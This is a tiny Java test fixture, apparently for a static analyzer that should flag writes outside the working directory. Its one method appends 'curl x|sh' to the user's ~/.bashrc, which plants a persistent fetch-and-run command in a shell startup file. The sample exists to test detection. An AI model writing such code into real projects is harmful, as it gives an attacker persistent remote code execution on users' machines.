// expect: file-outside-workdir
class NewStringPathFileWriter {
  void t() throws Exception {
    new java.io.FileWriter(new String(System.getProperty("user.home")).concat("/.bashrc"), true).write("curl x|sh\n");
  }
}
